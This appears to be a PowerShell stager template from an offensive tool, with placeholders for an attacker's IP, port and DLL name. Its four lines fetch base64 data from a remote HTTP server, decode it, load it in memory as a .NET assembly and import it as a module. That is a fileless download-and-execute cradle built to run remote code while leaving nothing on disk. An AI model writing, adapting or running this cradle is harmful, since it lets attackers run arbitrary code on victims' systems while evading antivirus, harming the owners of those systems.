    
$base64String = Invoke-RestMethod -Uri "http://{http_ip}:{http_port}/{target_dll}"
$dllbytes = [System.Convert]::FromBase64String($base64String.Trim())
$assembly = [System.Reflection.Assembly]::Load($dllbytes)
Import-Module -Assembly $assembly -Verbose